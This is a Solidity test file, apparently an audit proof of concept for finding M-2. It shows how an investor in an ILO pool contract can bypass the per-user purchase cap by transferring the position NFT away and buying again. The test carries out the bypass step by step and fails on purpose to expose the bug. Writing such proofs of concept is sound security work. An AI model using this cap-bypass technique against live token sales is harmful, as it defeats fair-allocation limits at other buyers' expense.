// SPDX-License-Identifier: MIT
pragma solidity =0.7.6;
pragma abicoder v2;

import "./IntegrationTestBase.PoC.sol";
import "../src/interfaces/IILOPool.sol";
import "../src/interfaces/IILOWhitelist.sol";

/// @notice M-2: transferring the position NFT resets maxCapPerUser for the buyer.
/// @dev maxCapPerUser is stored on the position (tokenId), and buy() mints a new position
///      whenever balanceOf(recipient) == 0. Transferring the NFT away makes that condition true,
///      so the buyer can buy the full cap again against a fresh raiseAmount of zero.
contract ILOPoolPoC_M2_NftTransferCapBypass is IntegrationTestBasePoC {
    address iloPool;

    function setUp() external {
        _setupBase();
        iloPool = _initPool(PROJECT_OWNER, _getInitPoolParams());
    }

    function _prepareInvestorAndRecipient() internal {
        vm.prank(PROJECT_OWNER);
        address[] memory accounts = new address[](2);
        accounts[0] = INVESTOR;
        accounts[1] = INVESTOR_2;
        IILOWhitelist(iloPool).batchWhitelist(accounts);

        vm.prank(INVESTOR);
        IERC20(USDC).approve(iloPool, 1000000000 ether);
        _writeTokenBalance(USDC, INVESTOR, 1000000000 ether);
    }

    function test_M2_NftTransferResetsMaxCapPerUser() external {
        _prepareInvestorAndRecipient();

        // First buy: 40000 of the 60000 per-user cap.
        vm.warp(SALE_START + 1);
        vm.prank(INVESTOR);
        (uint256 firstId,) = IILOPool(iloPool).buy(40000 ether, INVESTOR);

        // Second buy without transferring must revert (40000 + 40000 > 60000).
        vm.warp(SALE_START + 2);
        vm.prank(INVESTOR);
        vm.expectRevert(bytes("UC"));
        IILOPool(iloPool).buy(40000 ether, INVESTOR);

        // Transfer the position NFT away. The buyer now holds no position.
        vm.prank(INVESTOR);
        IILOPool(iloPool).transferFrom(INVESTOR, INVESTOR_2, firstId);
        assertEq(IILOPool(iloPool).balanceOf(INVESTOR), 0, "investor should hold no position");

        // Buy again. balanceOf(recipient) == 0, so a fresh NFT with raiseAmount 0 is minted.
        vm.warp(SALE_START + 3);
        vm.prank(INVESTOR);
        (uint256 secondId,) = IILOPool(iloPool).buy(40000 ether, INVESTOR);

        (, uint256 firstRaise,,) = IILOPool(iloPool).positions(firstId);
        (, uint256 secondRaise,,) = IILOPool(iloPool).positions(secondId);
        uint256 totalRaisedByInvestor = firstRaise + secondRaise;

        // The cap is meant to limit the buyer across all of their positions.
        assertEq(
            totalRaisedByInvestor,
            40000 ether,
            "BUG: transferring the NFT reset maxCapPerUser; investor raised 80000 against a 60000 cap"
        );
    }
}
